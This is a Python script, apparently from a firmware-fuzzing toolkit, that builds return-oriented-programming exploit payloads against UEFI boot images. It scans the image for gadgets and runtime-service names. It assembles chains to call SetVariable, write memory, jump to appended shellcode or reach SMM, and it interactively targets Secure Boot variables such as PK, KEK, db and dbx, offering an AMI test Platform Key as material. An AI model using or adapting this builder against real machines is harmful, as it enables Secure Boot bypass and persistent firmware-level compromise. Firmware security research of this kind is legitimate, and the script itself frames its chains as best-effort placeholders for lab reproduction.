#!/usr/bin/env python3
"""
build_rop_payload.py

Higher-level ROP payload builder for BootFuzz.

Calls the gadget search (generate_rop.py logic), scans the boot image for
interesting UEFI / boot functions, and emits a final byte buffer that can be
handed to generate_exploit.py.

What you can achieve once you have control of the instruction pointer depends
on the functions and gadgets present in the image:

  setvariable   – call Runtime Services SetVariable (persist boot entry, clear PK)
  call          – call an arbitrary address you supply (or one found in the image)
  write_mem     – write a value to an address (needs pop + mov/store gadgets)
  shellcode     – pivot or jump to appended shellcode
  list          – only report gadgets and interesting functions; do not build

The tool never claims a working exploit. It produces a best-effort chain from
the gadgets it can see and documents the gaps.
"""

import argparse
import struct
import subprocess
import sys
from pathlib import Path

# ---------------------------------------------------------------------------
# Interesting function names commonly useful after a boot-image control-flow
# hijack. The scanner looks for these as ASCII / UTF-16LE strings.
# ---------------------------------------------------------------------------
INTERESTING = [
    "SetVariable",
    "GetVariable",
    "AllocatePool",
    "FreePool",
    "CopyMem",
    "SetMem",
    "LocateProtocol",
    "HandleProtocol",
    "InstallProtocolInterface",
    "SmmCommunicate",
    "ExitBootServices",
    "LoadImage",
    "StartImage",
    "ConnectController",
    "RaiseTPL",
    "RestoreTPL",
]

ARCH_PTR = {
    "x86_64": 8,
    "i386": 4,
    "aarch64": 8,
    "arm": 4,
    "mips": 4,
    "mipsel": 4,
    "mips64": 8,
    "ppc": 4,
    "ppc64": 8,
    "riscv64": 8,
}


def find_interesting_functions(data: bytes) -> list[tuple[str, int]]:
    """Return (name, file_offset) for every interesting string found."""
    hits = []
    for name in INTERESTING:
        # ASCII
        idx = 0
        raw = name.encode("ascii")
        while True:
            pos = data.find(raw, idx)
            if pos == -1:
                break
            hits.append((name, pos))
            idx = pos + 1
        # UTF-16LE (common in UEFI)
        raw16 = name.encode("utf-16le")
        idx = 0
        while True:
            pos = data.find(raw16, idx)
            if pos == -1:
                break
            hits.append((name + " (utf16)", pos))
            idx = pos + 1
    # de-duplicate keeping first occurrence of each plain name
    seen = set()
    unique = []
    for name, off in hits:
        key = name.split()[0]
        if key not in seen:
            seen.add(key)
            unique.append((name, off))
    return unique


def find_simple_gadgets(data: bytes, arch: str, limit: int = 30) -> list[tuple[int, str]]:
    """
    Thin wrapper around the Capstone scan already used by generate_rop.py.
    Returns (file_offset, disassembly) pairs.
    """
    try:
        sys.path.insert(0, str(Path(__file__).resolve().parent))
        from generate_rop import find_gadgets_capstone
        return find_gadgets_capstone(data, arch, limit)
    except Exception:
        return []


def pick_pop_ret(gadgets: list[tuple[int, str]]) -> tuple[int, str] | None:
    """Prefer a pop-ret style gadget when one is present."""
    for off, text in gadgets:
        low = text.lower()
        if "pop" in low and "ret" in low:
            return off, text
    for off, text in gadgets:
        if "ret" in text.lower():
            return off, text
    return gadgets[0] if gadgets else None


def build_chain(
    goal: str,
    gadgets: list[tuple[int, str]],
    functions: list[tuple[str, int]],
    arch: str,
    call_target: int | None,
    write_addr: int | None,
    write_value: int | None,
    shellcode: bytes,
) -> tuple[bytes, str]:
    """
    Build a best-effort chain. Returns (bytes, human-readable explanation).
    """
    ptr = ARCH_PTR.get(arch, 8)
    endian = "<" if arch not in ("mips", "ppc", "ppc64") else ">"

    def pack(v: int) -> bytes:
        return struct.pack(endian + ("Q" if ptr == 8 else "I"), v & ((1 << (ptr * 8)) - 1))

    pop = pick_pop_ret(gadgets)
    explanation = []

    if goal == "list":
        return b"", "list-only mode; no chain emitted"

    if not pop:
        explanation.append("No usable pop/ret gadget found; emitting a placeholder skeleton.")
        # minimal placeholder so the file is non-empty
        return b"\x90" * 16 + pack(0x41414141), "\n".join(explanation)

    pop_off, pop_text = pop
    explanation.append(f"Using gadget at file offset 0x{pop_off:x}: {pop_text}")

    chain: list[int] = []

    if goal == "setvariable":
        # Look for SetVariable string; the real function address is not known
        # from a string hit, so we document that the user must replace it.
        sv = next((off for name, off in functions if name.startswith("SetVariable")), None)
        target = call_target if call_target is not None else (sv or 0x0)
        explanation.append(
            "Goal: call SetVariable. "
            "String hit is only a name reference; replace the target with the real "
            "Runtime Services function pointer once you have it from the image."
        )
        chain = [pop_off, 0x0, 0x0, 0x0, target]  # dummy args + call

    elif goal == "call":
        target = call_target if call_target is not None else 0x0
        explanation.append(f"Goal: call user-supplied target 0x{target:x}")
        chain = [pop_off, target]

    elif goal == "write_mem":
        addr = write_addr if write_addr is not None else 0x0
        val = write_value if write_value is not None else 0x41414141
        explanation.append(f"Goal: write 0x{val:x} to 0x{addr:x} (needs a store gadget; using pop as stand-in)")
        chain = [pop_off, addr, val]

    elif goal == "shellcode":
        explanation.append("Goal: jump to appended shellcode (user must ensure the landing address is executable)")
        # chain ends with a ret into the shellcode that follows
        chain = [pop_off]
        payload = b"".join(pack(c) for c in chain) + shellcode
        return payload, "\n".join(explanation)

    elif goal == "smm":
        explanation.append("Goal: SmmCommunicate-style call (placeholder). Supply the real entry and buffer.")
        chain = [pop_off, 0x100]  # dummy buffer size stand-in

    else:
        explanation.append(f"Unknown goal {goal}; emitting raw gadget address")
        chain = [pop_off]

    payload = b"".join(pack(c) for c in chain)
    if shellcode and goal != "shellcode":
        payload += shellcode
        explanation.append(f"Appended {len(shellcode)} bytes of user shellcode")
    return payload, "\n".join(explanation)



# ---------------------------------------------------------------------------
# Interactive selection helpers
# ---------------------------------------------------------------------------

COMMON_VARIABLES = [
    ("PK",           "Platform Key (Secure Boot root)"),
    ("KEK",          "Key Exchange Key"),
    ("db",           "Authorized signature database"),
    ("dbx",          "Forbidden signature database"),
    ("BootOrder",    "Boot order list"),
    ("Boot0000",     "First boot entry"),
    ("SecureBoot",   "Secure Boot enable flag"),
    ("SetupMode",    "Setup mode flag"),
    ("Custom",       "Type your own variable name"),
]

COMMON_GUIDS = [
    ("8BE4DF61-93CA-11D2-AA0D-00E098032B8C", "EFI Global Variable"),
    ("D719B2CB-3D3A-4596-A3BC-DAD00E67656F", "EFI Image Security Database"),
    ("Custom", "Type a GUID"),
]

COMMON_ATTRS = [
    (0x00000007, "NV | BS | RT (non-volatile, boot+runtime)"),
    (0x00000006, "BS | RT"),
    (0x00000003, "NV | BS"),
    (0x00000001, "NV only"),
]

SMM_OPTIONS = [
    ("SmmCommunicate", "Call SmmCommunicate (needs communicate buffer)"),
    ("Custom", "Supply your own SMM entry address"),
]


def _prompt_choice(title: str, options: list[tuple], allow_custom_text: bool = False) -> str | int | None:
    """Print a numbered list and return the chosen value (or None on EOF/empty)."""
    print(f"\n{title}")
    for i, item in enumerate(options, 1):
        label = item[0] if isinstance(item, tuple) else item
        desc = item[1] if isinstance(item, tuple) and len(item) > 1 else ""
        extra = f"  – {desc}" if desc else ""
        print(f"  {i}. {label}{extra}")
    try:
        raw = input("Select number (or Enter to skip): ").strip()
    except EOFError:
        return None
    if not raw:
        return None
    try:
        idx = int(raw) - 1
        if 0 <= idx < len(options):
            chosen = options[idx]
            val = chosen[0] if isinstance(chosen, tuple) else chosen
            if val == "Custom" and allow_custom_text:
                custom = input("Enter custom value: ").strip()
                return custom or None
            return val
    except ValueError:
        pass
    print("Invalid selection")
    return None


def interactive_setvariable() -> dict:
    """Ask the user which variable to set and collect key material."""
    name = _prompt_choice("UEFI variable to set:", COMMON_VARIABLES, allow_custom_text=True) or "PK"

    # Suggest the usual GUID for this variable
    suggested = {
        "PK": COMMON_GUIDS[0],
        "KEK": COMMON_GUIDS[0],
        "db": COMMON_GUIDS[1],
        "dbx": COMMON_GUIDS[1],
    }.get(name, COMMON_GUIDS[0])
    print(f"\nSuggested GUID for {name}: {suggested[0]} ({suggested[1]})")
    guid = _prompt_choice("Vendor GUID (suggested is pre-selected as 1 if you just press Enter later):",
                          COMMON_GUIDS, allow_custom_text=True) or suggested[0]

    print("\nAttributes control where the variable lives and who can read it.")
    print("  Most Secure Boot keys use NV|BS|RT (non-volatile, visible at boot and runtime).")
    attr = _prompt_choice("Attributes:", [(hex(a), d) for a, d in COMMON_ATTRS])
    attributes = int(attr, 16) if isinstance(attr, str) and attr.startswith("0x") else 7

    # Key / cert material
    print(f"\nMaterial for {name}:")
    print("  1. I already have a key/cert/.db file")
    print("  2. Use the built-in AMI test Platform Key (PK only)")
    print("  3. Generate a placeholder test blob for me")
    print("  4. Skip (no file)")
    try:
        choice = input("Select (1-4): ").strip()
    except EOFError:
        choice = "4"

    key_file = None
    if choice == "1":
        path = input("Path to your key/cert/.db file: ").strip()
        if path and Path(path).is_file():
            key_file = path
        else:
            print("[!] File not found, continuing without it")
    elif choice == "2" and name == "PK":
        key_file = "USE_AMI_TEST_PK"
    elif choice == "3":
        key_file = "GENERATE_PLACEHOLDER"

    return {
        "var_name": name,
        "guid": guid,
        "attributes": attributes,
        "data": "",
        "key_file": key_file,
    }


def interactive_smm() -> dict:
    """Ask which SMM path to attempt."""
    choice = _prompt_choice("SMM target:", SMM_OPTIONS, allow_custom_text=True)
    try:
        size = input("Communicate buffer size (decimal, Enter for 0x100): ").strip()
    except EOFError:
        size = ""
    return {
        "smm_target": choice or "SmmCommunicate",
        "buffer_size": int(size) if size.isdigit() else 0x100,
    }


def interactive_call(functions: list[tuple[str, int]]) -> int | None:
    """List discovered functions and let the user pick one by number."""
    if not functions:
        print("No interesting functions found in the image.")
        return None
    print("\nInteresting functions found:")
    for i, (name, off) in enumerate(functions, 1):
        print(f"  {i}. {name}  @ file offset 0x{off:08x}")
    try:
        raw = input("Select number to use as call target (Enter to skip): ").strip()
    except EOFError:
        return None
    if not raw:
        return None
    try:
        idx = int(raw) - 1
        if 0 <= idx < len(functions):
            name, off = functions[idx]
            print(f"[!] Using file offset 0x{off:x} of '{name}' as placeholder.")
            print("    This is NOT the real function address; replace it after you resolve the pointer.")
            return off
    except ValueError:
        pass
    print("Invalid selection")
    return None


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Build a final ROP payload from gadgets and interesting functions in a boot image"
    )
    parser.add_argument("module", type=Path, help="Boot image or extracted module")
    parser.add_argument("--arch", default="x86_64", help="Architecture (x86_64, mips, aarch64, …)")
    parser.add_argument(
        "--goal",
        choices=["setvariable", "call", "write_mem", "shellcode", "smm", "list"],
        default="list",
        help="What the chain should try to achieve",
    )
    parser.add_argument("--interactive", action="store_true",
                        help="Prompt for variable / function / SMM choices")
    parser.add_argument("--call-target", type=lambda x: int(x, 0), default=None,
                        help="Address to call (for --goal call or to override setvariable)")
    parser.add_argument("--write-addr", type=lambda x: int(x, 0), default=None)
    parser.add_argument("--write-value", type=lambda x: int(x, 0), default=None)
    parser.add_argument("--shellcode", type=Path, help="Optional shellcode file to append")
    parser.add_argument("-o", "--output", type=Path, default=Path("./rop_payload"))
    parser.add_argument("--limit", type=int, default=20, help="Max gadgets to consider")
    args = parser.parse_args()

    if not args.module.is_file():
        print(f"error: module not found: {args.module}", file=sys.stderr)
        return 1

    args.output.mkdir(parents=True, exist_ok=True)
    data = args.module.read_bytes()

    # 1. Interesting functions
    functions = find_interesting_functions(data)
    fn_report = args.output / "interesting_functions.txt"
    lines = [f"{name} @ file offset 0x{off:08x}" for name, off in functions]
    fn_report.write_text("\n".join(lines) + ("\n" if lines else "(none found)\n"))
    print(f"[+] {len(functions)} interesting function name(s) → {fn_report}")

    # 2. Gadgets (reuse generate_rop Capstone scan; also invoke full script for the report)
    gadgets = find_simple_gadgets(data, args.arch, args.limit)
    rop_dir = args.output / "rop"
    rop_dir.mkdir(exist_ok=True)
    try:
        subprocess.run(
            [sys.executable, str(Path(__file__).parent / "generate_rop.py"),
             "--arch", args.arch, str(args.module), "-o", str(rop_dir),
             "--limit", str(args.limit)],
            check=False,
            timeout=90,
            capture_output=True,
        )
    except Exception:
        pass
    print(f"[+] {len(gadgets)} gadget candidate(s) from Capstone scan")

    # 3. Build
    # Interactive selection (only when requested)
    extra_info = ""
    if args.interactive:
        if args.goal == "setvariable":
            info = interactive_setvariable()
            key_note = ""
            kf = info.get("key_file")
            if kf == "GENERATE_PLACEHOLDER" or kf == "USE_AMI_TEST_PK":
                tool = Path(__file__).parent / "uefi_key_tool.py"
                out_key = args.output / f"{info['var_name']}_material.bin"
                cmd = [sys.executable, str(tool), "--var", info["var_name"], "-o", str(out_key)]
                if kf == "USE_AMI_TEST_PK":
                    cmd.append("--use-ami-test-pk")
                else:
                    cmd.append("--placeholder")
                subprocess.run(cmd, check=False)
                if out_key.is_file():
                    key_note = f"Key material: {out_key}\n"
                    print(f"[+] Key material written to {out_key}")
            elif kf and Path(kf).is_file():
                tool = Path(__file__).parent / "uefi_key_tool.py"
                out_key = args.output / f"{info['var_name']}_material.bin"
                subprocess.run(
                    [sys.executable, str(tool), "--var", info["var_name"],
                     "--input", kf, "-o", str(out_key)],
                    check=False,
                )
                if out_key.is_file():
                    key_note = f"Key material (wrapped): {out_key}\n"
                    print(f"[+] Wrapped key material → {out_key}")
            extra_info = (
                f"Variable: {info['var_name']}\n"
                f"GUID: {info['guid']}\n"
                f"Attributes: 0x{info['attributes']:x}\n"
                f"{key_note}"
            )
            print(f"[+] Selected variable: {info['var_name']}")
        elif args.goal == "smm":
            info = interactive_smm()
            extra_info = f"SMM target: {info['smm_target']}\nBuffer size: {info['buffer_size']}\n"
            print(f"[+] Selected SMM target: {info['smm_target']}")
        elif args.goal == "call":
            chosen = interactive_call(functions)
            if chosen is not None and args.call_target is None:
                args.call_target = chosen

    shellcode = args.shellcode.read_bytes() if args.shellcode and args.shellcode.is_file() else b""
    payload, explanation = build_chain(
        args.goal, gadgets, functions, args.arch,
        args.call_target, args.write_addr, args.write_value, shellcode,
    )

    if args.goal != "list":
        out_bin = args.output / "final_payload.bin"
        out_bin.write_bytes(payload)
        print(f"[+] Final payload ({len(payload)} bytes) → {out_bin}")

    (args.output / "README_ROP_PAYLOAD.txt").write_text(
        f"Goal: {args.goal}\nArchitecture: {args.arch}\nModule: {args.module.name}\n\n"
        f"{extra_info}"
        f"{explanation}\n\n"
        "Next step:\n"
        "  python3 scripts/generate_exploit.py final_payload.bin --type generic -o ./lab\n"
        "  ./scripts/prepare_qemu_repro.sh -a {arch} -o ./qemu <original_image> ./lab/payload.bin\n"
        .format(arch=args.arch)
    )
    print(f"[+] Explanation → {args.output / 'README_ROP_PAYLOAD.txt'}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
